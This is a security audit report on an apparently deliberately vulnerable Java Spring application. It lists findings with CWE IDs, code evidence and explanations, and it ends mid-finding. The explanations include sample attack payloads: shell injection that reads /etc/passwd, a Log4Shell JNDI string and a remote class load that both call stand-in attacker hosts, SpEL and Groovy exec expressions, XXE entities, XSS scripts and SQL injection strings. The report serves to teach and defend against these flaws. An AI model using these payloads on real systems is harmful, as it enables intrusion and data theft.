
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI service exposed on all interfaces
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on port 1099 with no authentication, no `java.rmi.server.hostname`/`RMIServerSocketFactory` restriction, and no `SecurityManager` or codebase restrictions. Any network-reachable client can connect to the registry and invoke the exported remote object. Additionally, unauthenticated RMI endpoints are a well-known attack surface: depending on the JDK version, attackers can abuse RMI deserialization of remote invocation data (e.g., via known gadget chains against the RMI registry/distributed garbage collector) to achieve remote code execution. Impact: unauthorized remote method invocation and potential RCE if the service is exposed to an untrusted network.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The user-supplied `filepath` parameter is concatenated into a string passed to `sh -c`, so any shell metacharacters are executed. An attacker requests `/codeinject?filepath=/tmp;cat /etc/passwd` (or `` `id` ``, `$(...)`, `&& cmd`) and achieves arbitrary command execution on the server, leading to full system compromise.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` request header is concatenated into a `sh -c` command. Sending `Host: hacked by joychou;cat /etc/passwd` (or any header value with shell metacharacters) results in arbitrary command execution as the application user.

### [MEDIUM] Command injection only mitigated by blacklist filter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:53-57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The endpoint relies on a blacklist-based `cmdFilter` rather than eliminating shell interpretation (e.g., not using `sh -c`, or strict allowlisting of the input). Blacklist filters are commonly bypassable (encoding tricks, unblocked metacharacters/commands), leaving a likely command injection path. Even if the current filter blocks known payloads, the design is fragile and the input should be strictly validated or the command executed without a shell.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: attacker-controlled Origin reflected with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects any attacker-supplied `Origin` header verbatim into `Access-Control-Allow-Origin` while also setting `Access-Control-Allow-Credentials: true`. An attacker can host a page that issues a cross-origin request (with `credentials: "include"`) to `/cors/vuln/origin` from a victim's browser; the response will be readable by the attacker's JavaScript since the ACAO header matches the attacker's origin. Any sensitive data returned to authenticated users (session cookies are sent) can be exfiltrated, e.g. the user info JSON returned by the similar `/cors/sec/checkOrigin` pattern. The fix is to validate the origin against a strict whitelist before reflecting it.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded then passed directly to `ObjectInputStream.readObject()` with no class filtering. An attacker can supply a ysoserial gadget payload (e.g., CommonsCollections, as noted in the code's own comment) to achieve unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via enableDefaultTyping (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` combined with deserializing attacker-supplied JSON into `Object.class` allows the attacker to instantiate arbitrary classes from the classpath (e.g., `JndiRealmFactory` / JNDI injection gadgets, as hinted in the commented payload at line 87), leading to remote code execution via unauthenticated HTTP parameter `payload`.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint relies on a blacklist-based `ObjectInputStream` subclass. Blacklists are inherently incomplete: any gadget class not on the list (newer libraries, other gadget chains) still permits RCE. A whitelist (allow-list of expected classes) should be used instead.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson deserialization leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The controller passes attacker-controlled POST body directly to `JSON.parseObject` without disabling autoType. Depending on the fastjson version, an attacker can supply a `{"@type": "..."}` payload (e.g., `TemplatesImpl` gadget as demonstrated in the `main` method at line 32–33, or JNDI-based gadgets like `JdbcRowSetImpl`) to achieve arbitrary code execution. The endpoint returns exception details (`e.toString()`), aiding payload refinement. Impact: unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path Traversal in File Upload via `getOriginalFilename()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (also line 144)
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The client fully controls the `filename` in the multipart `Content-Disposition` header. By supplying a filename such as `../../../../etc/cron.d/evil` or `..\\..\\webapps\\app\\shell.jsp`, an attacker can write arbitrary attacker-controlled bytes to any path writable by the application user, outside the intended `/tmp/` upload directory. This enables overwriting configuration files, dropping web shells into web roots, or writing cron entries, leading to remote code execution. The same flaw exists in `uploadPicture` (line 144), where the suffix whitelist does not prevent traversal (e.g., `../../x.jpg`) and the file is written with attacker-controlled content. No canonicalization or filename sanitization is performed.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT signature not verified when reading nickname from token
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
```
- **Explanation**: The `/jwt/getName` endpoint takes the raw `USER_COOKIE` JWT and extracts the nickname via `JwtUtils.getNicknameByJavaJwt`, which decodes the token without verifying its signature (unlike the generation path, no `JWT.require(...).verify()` is applied on this read path). An attacker can forge an arbitrary JWT (e.g., set the `user`/`nickname` claim to any value, or use `alg: none`/a different key) and have the application trust the forged identity claim. Since this value is used as the user's identity, this allows authentication/authorization bypass (impersonation of any user) by simply setting a crafted cookie.

### [LOW] Session cookie missing HttpOnly attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-44`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);
cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
```
- **Explanation**: The JWT cookie is set with `Secure` but without `HttpOnly`, so client-side JavaScript can read the token. Any XSS in the application lets an attacker exfiltrate the JWT and reuse it to impersonate the victim for up to 1 day.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI lookup injection via user input logged with Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (improper neutralization of special elements used in an expression statement / CWE-502-adjacent RCE via JNDI injection)
- **Evidence**:
```
private static final Logger logger = LogManager.getLogger("Log4j");

@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
```
- **Explanation**: Attacker-controlled `token` is passed directly to Log4j 2 logging. If a vulnerable Log4j 2 version (< 2.15, per the comment "Fix: Update log4j to lastet version") is on the classpath, a request such as `/log4j?token=${jndi:ldap://attacker.com/x}` triggers message lookup, causing the server to fetch and execute a malicious LDAP/RMI reference — unauthenticated remote code execution. Impact: full server compromise. Fix: upgrade Log4j to ≥ 2.17.1 (or 2.15+), or set `log4j2.formatMsgNoLookups=true` / remove `${...}` lookups.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in `/path_traversal/vul` endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The user-supplied `filepath` parameter is passed directly to file reading with no validation or canonicalization. An attacker can supply `../../../../../etc/passwd` (or an absolute path like `/etc/shadow`) to read arbitrary files on the server, with contents returned base64-encoded in the HTTP response. This leads to disclosure of sensitive files such as configuration files, credentials, and private keys.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-95
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The attacker-controlled request body is passed directly to `ExpressRunner.execute()` with no sandbox restrictions. QLExpress allows arbitrary Java method invocation, so an attacker can load a remote class via `new java.net.URLClassLoader([new java.net.URL('http://evil:8888/')]).loadClass('Hello').newInstance()` (as shown in the code comment) and achieve full remote code execution on the server.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()`. An attacker sends `GET /rce/runtime/exec?cmd=id` (or any command) and gets the command output in the HTTP response, achieving full unauthenticated remote code execution.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The attacker-controlled `cmd` parameter is executed via `/bin/sh -c`, allowing arbitrary shell command execution (e.g., `/rce/ProcessBuilder?cmd=cat%20/etc/passwd`) with output returned to the attacker.

### [CRITICAL] Remote Code Execution via ScriptEngine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is embedded into a `load()` call evaluated by the Nashorn JS engine. An attacker hosts a malicious JS file that invokes `java.lang.Runtime.getRuntime().exec(...)` and supplies its URL; the server fetches and executes it, yielding RCE. The URL string is also not escaped, allowing injection of arbitrary JS code into the eval'd string.

### [CRITICAL] Insecure Deserialization / RCE via SnakeYAML
- **File`: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows instantiation of arbitrary classes via YAML tags (e.g., `!!javax.script.ScriptEngineManager` with a `URLClassLoader` loading a remote JAR), leading to unauthenticated RCE as demonstrated by the yaml-payload technique.

### [CRITICAL] Arbitrary Code Execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The attacker-supplied `content` parameter is evaluated as Groovy code (e.g., `"open -a Calculator".execute()` or `Runtime.getRuntime().exec(...)`), giving unauthenticated remote code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [HIGH] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a `Statement`. An attacker can supply e.g. `?username=' OR '1'='1` or a UNION/stacked payload to bypass the WHERE clause and dump arbitrary table data (including password hashes) from the database.

### [HIGH] SQL Injection despite PreparedStatement usage (concatenated query)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user input is concatenated into the SQL string *before* it is passed to `prepareStatement`, so parameterization provides no protection. Payloads like `?username=joychou' or 'a'='a` cause authentication-bypass-style logic or data exfiltration identical to the plain `Statement` case.

### [HIGH] SQL Injection via MyBatis `${}` mapping (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The raw `username` request parameter is passed to a MyBatis mapper that interpolates it into the SQL (per the documented query `where username = 'joychou' or '1'='1'`, i.e. `${}` substitution). An attacker can inject arbitrary SQL conditions or UNION queries to extract data from any table.

### [HIGH] SQL Injection via MyBatis `${}` in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The mapper interpolates the unsanitized `username` into a LIKE clause (`like '%joychou' or '1'='1%'`), allowing injection of `or '1'='1` or UNION-based payloads to return all rows / arbitrary data.

### [HIGH] ORDER BY SQL Injection via MyBatis `${}` (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into the `ORDER BY` clause without validation (`order by id desc--`). Since ORDER BY cannot be parameterized, an attacker can inject subqueries (e.g. `?sort=(select ...)` or `if(...)` payloads) to perform boolean/error-based data exfiltration.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.URLConnection` with no scheme or host validation. An attacker can request `file:///etc/passwd`, `http://169.254.169.254/latest/meta-data/`, or internal services, and redirects are followed by default, allowing access to internal network resources and cloud metadata credentials.

### [CRITICAL] SSRF via user-controlled URL with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: Same as above — unvalidated URL fetched server-side with redirects followed, enabling internal network scanning, access to internal services, and file protocol reads.

### [CRITICAL] SSRF via openStream — arbitrary protocol/file read
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-131`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: No validation on `url`; `URL.openStream()` supports `file://`, `http://`, `jar://`, `ftp://`, etc. An attacker can read local files (`file:///etc/passwd`), access internal services, or use `jar://` for further exploitation. Response content is streamed back to the attacker.

### [CRITICAL] SSRF via HttpAsyncClients with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: Unvalidated URL passed to an async HTTP client with redirects followed by default; attacker can reach internal network hosts and cloud metadata endpoints.

### [HIGH] SSRF via RestTemplate with redirects followed
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Unlike `vuln1` (which bans redirects), this endpoint uses `RequestHttp` with no redirect restriction and no URL validation, allowing SSRF to internal services; redirects can be used to bypass any host-based checks.

### [HIGH] SSRF via Hutool HttpUtil.get with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: User-supplied URL fetched directly with no scheme/host checks, enabling requests to internal network services and return of the response body to the attacker.

### [MEDIUM] DNS rebinding bypass of SSRF check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The endpoint explicitly disables DNS caching (negative TTL set to 0, and the comment indicates TTL zero), so the DNS resolution performed during `checkSSRFWithoutRedirect` can differ from the resolution at request time. An attacker controlling a DNS name can return a safe public IP during validation and an internal IP (e.g., 169.254.169.254) when `HttpUtil.get` executes, bypassing the SSRF protection (TOCTOU DNS rebinding).

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The user-supplied `template` request parameter is passed directly to `Velocity.evaluate()`, which evaluates it as a Velocity template. An attacker can inject Velocity directives/expressions (e.g., `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`) to invoke arbitrary Java methods, achieving unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection via HTTP parameter
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The user-controlled `value` request parameter is parsed and evaluated as a SpEL expression with a default `StandardEvaluationContext`, which allows type references and method invocation. An attacker can send e.g. `T(java.lang.Runtime).getRuntime().exec("calc")` to `/spel/vuln1` to achieve unauthenticated remote code execution.

### [CRITICAL] SpEL Expression Injection via template evaluation
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: The attacker-supplied `value` is parsed as a SpEL template and evaluated against a `StandardEvaluationContext`. Any expression wrapped in `#{...}` (e.g. `#{T(java.lang.Runtime).getRuntime().exec('whoami')}`) is executed, giving unauthenticated remote code execution at `/spel/vuln2`. The `/spel/sec` endpoint using `SimpleEvaluationContext` shows the correct mitigation.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via `redirect:` prefix concatenation
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly to the Spring `redirect:` view name with no validation. A request like `/urlRedirect/redirect?url=http://evil.com` makes Spring issue a redirect to the attacker-controlled site, enabling phishing via a trusted domain.

### [HIGH] Open Redirect via attacker-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` request parameter is set directly as the `Location` header with no validation, so `/urlRedirect/setHeader?url=http://evil.com` redirects victims to any attacker-controlled URL. Because it returns a 301, browsers may cache the redirect, amplifying the phishing impact.

### [HIGH] Open Redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The user-controlled `url` is passed straight to `HttpServletResponse.sendRedirect()` without any whitelist check (unlike the secured `/sendRedirect/sec` endpoint). Any external URL can be supplied, allowing attackers to abuse the trusted application domain for phishing redirects.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped user input
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the HTTP response body with `text/html` content type (Spring `@ResponseBody` on a `String` returns `text/html` by default). An attacker can craft a URL like `/xss/reflect?xss=<script>alert(document.cookie)</script>` and send it to a victim; the injected JavaScript executes in the victim's browser session, enabling cookie theft, session hijacking, or defacement.

### [HIGH] Stored XSS via cookie value reflected without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-46, 57-59`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The attacker-controlled `xss` parameter is stored into a cookie without validation, then reflected back unescaped by `/xss/stored/show`. A victim tricked into visiting `/xss/stored/store?xss=<script>...</script>` and then `/xss/stored/show` executes the attacker's script. Since the payload persists in the cookie, the XSS triggers on every subsequent visit to `/stored/show` until the cookie expires, making it a stored/persistent XSS.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream deserialization allowing RCE
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, disabling all XStream type restrictions. An attacker can POST a crafted XML payload instantiating dangerous gadget classes (e.g., via known XStream RCE gadget chains such as `EventHandler`/`ProcessBuilder` chains), leading to remote code execution on the server. Even on patched XStream versions, granting `AnyTypePermission` re-enables all known deserialization gadgets. Impact: full server compromise.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default `XMLReader` resolves external entities. An attacker POSTs XML with a DOCTYPE defining an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to `/xxe/xmlReader/vuln`, allowing local file read, SSRF to internal services, or denial of service via billion-laughs entity expansion.

### [HIGH] XXE in SAXBuilder (JDOM2) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` with default configuration enables external entity resolution. Attacker-controlled XML at `/xxe/SAXBuilder/vuln` can read local files or perform SSRF via external entity definitions.

### [HIGH] XXE in SAXReader (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` with default settings resolves external entities. Attacker-supplied XML at `/xxe/SAXReader/vuln` enables local file disclosure and SSRF.

### [HIGH] XXE in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The factory is not configured to disable DTDs or external entities, so attacker XML at `/xxe/SAXParser/vuln` can read local files or perform SSRF.

### [HIGH] XXE in Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester uses an underlying SAX parser with default (insecure) entity resolution. Attacker XML at `/xxe/Digester/vuln` allows file read/SSR.

### [HIGH] XXE in DocumentBuilder endpoint with response echo
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` has no hardening features set. Attacker XML at `/xxe/DocumentBuilder/vuln` can read local files or perform SSRF; the parsed node values are returned in the HTTP response (lines 245-255), making this a non-blind XXE with direct exfiltration of file contents.

### [HIGH] XXE via XInclude in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities or DTDs. Attacker XML at `/xxe/DocumentBuilder/xinclude/vuln` using `<xi:include href="file:///etc/passwd" parse="text"/>` can read local files or perform SSRF.

### [HIGH] XXE in XMLReader obtained from SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: No hardening features are applied to the parser. Attacker XML at `/xxe/XMLReader/vuln` enables local file disclosure and SSRF via external entities.

### [HIGH] XXE in DocumentHelper (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` resolves external entities on dom4j versions below 2.1.1. Attacker XML at `/xxe/DocumentHelper/vuln` can read local files or perform SSRF unless the dependency is patched.

### [HIGH] XXE via XMLBeam / Spring Data ProjectedPayload (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: XMLBeam `ProjectedPayload` binding of attacker-supplied XML is vulnerable to XXE (CVE-2018-1259) in vulnerable XMLBeam versions. An attacker POSTs XML with an external entity to `/xxe/xmlbeam/vuln`; the resolved value is reflected in the response (`hello, %s!`), enabling direct exfiltration of local files or SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via malicious XLSX upload (Apache POI OOXML parsing)
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
